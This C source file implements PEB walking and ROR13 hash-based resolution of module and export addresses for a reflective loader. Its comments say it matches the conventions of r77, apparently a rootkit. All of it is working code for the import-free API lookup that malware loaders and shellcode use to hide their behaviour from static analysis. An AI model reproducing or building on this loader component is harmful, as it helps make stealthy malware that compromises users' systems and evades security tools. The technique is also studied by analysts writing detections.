/*
 * peb.c - PEB-based function resolution for reflective loader
 *
 * Uses ROR13 hash (matching r77 convention) to resolve module handles
 * and exported function addresses without relying on any imports.
 * This is used by the reflective loader (reflective.c) which must be
 * fully position-independent.
 */

#include <windows.h>
#include <winternl.h>

/* ============================================================================
 * NT structures for PEB walking (minimal, for reflective loader use)
 * ============================================================================ */

typedef struct _RK_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    LPVOID DllBase;
    LPVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} RK_LDR_DATA_TABLE_ENTRY, *PRK_LDR_DATA_TABLE_ENTRY;

typedef struct _RK_PEB_LDR_DATA {
    DWORD Length;
    DWORD Initialized;
    LPVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
} RK_PEB_LDR_DATA, *PRK_PEB_LDR_DATA;

typedef struct _RK_PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2;
#ifdef _WIN64
    BYTE Reserved3[4];
#endif
    LPVOID Reserved4[2];
    PRK_PEB_LDR_DATA Ldr;
} RK_PEB, *PRK_PEB;

/* ============================================================================
 * ROR13 hash-based module lookup (matches r77 convention)
 *
 * Walks the PEB's InMemoryOrderModuleList and computes a ROR13 hash
 * of each module's BaseDllName. The hash is computed over the raw bytes
 * of the UNICODE_STRING buffer (treating each char as its low byte,
 * uppercased) to match r77's implementation.
 * ============================================================================ */

LPVOID PebGetModuleHandle(DWORD moduleHash) {
#ifdef _WIN64
    PRK_PEB_LDR_DATA ldr = ((PRK_PEB)__readgsqword(0x60))->Ldr;
#else
    PRK_PEB_LDR_DATA ldr = ((PRK_PEB)__readfsdword(0x30))->Ldr;
#endif

    PRK_LDR_DATA_TABLE_ENTRY first = (PRK_LDR_DATA_TABLE_ENTRY)ldr->InMemoryOrderModuleList.Flink;
    PRK_LDR_DATA_TABLE_ENTRY entry = first;

    do {
        DWORD hash = 0;
        if (entry->BaseDllName.Buffer) {
            for (USHORT i = 0; i < entry->BaseDllName.Length; i++) {
                CHAR c = ((LPCSTR)entry->BaseDllName.Buffer)[i];
                hash = ((hash >> 13) | (hash << 19)) + (c >= 'a' ? c - 0x20 : c);
            }
        }
        if (hash == moduleHash) return entry->DllBase;
    } while ((entry = (PRK_LDR_DATA_TABLE_ENTRY)entry->InMemoryOrderModuleList.Flink) != first);

    return NULL;
}

/* ============================================================================
 * ROR13 hash-based function lookup
 *
 * Given a module hash, resolves the module base via PebGetModuleHandle,
 * then walks the export directory computing ROR13 hashes of each
 * exported function name until a match is found.
 * ============================================================================ */

LPVOID PebGetProcAddress(DWORD moduleHash, DWORD functionHash) {
    LPBYTE dllBase = (LPBYTE)PebGetModuleHandle(moduleHash);
    if (!dllBase) return NULL;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)dllBase;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(dllBase + dosHeader->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)(
        dllBase + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    LPDWORD names    = (LPDWORD)(dllBase + exports->AddressOfNames);
    LPWORD  ordinals = (LPWORD)(dllBase + exports->AddressOfNameOrdinals);
    LPDWORD funcs    = (LPDWORD)(dllBase + exports->AddressOfFunctions);

    for (DWORD i = 0; i < exports->NumberOfNames; i++, names++, ordinals++) {
        DWORD hash = 0;
        for (LPCSTR fn = (LPCSTR)(dllBase + *names); *fn; fn++) {
            hash = ((hash >> 13) | (hash << 19)) + *fn;
        }
        if (hash == functionHash) {
            return dllBase + funcs[*ordinals];
        }
    }

    return NULL;
}
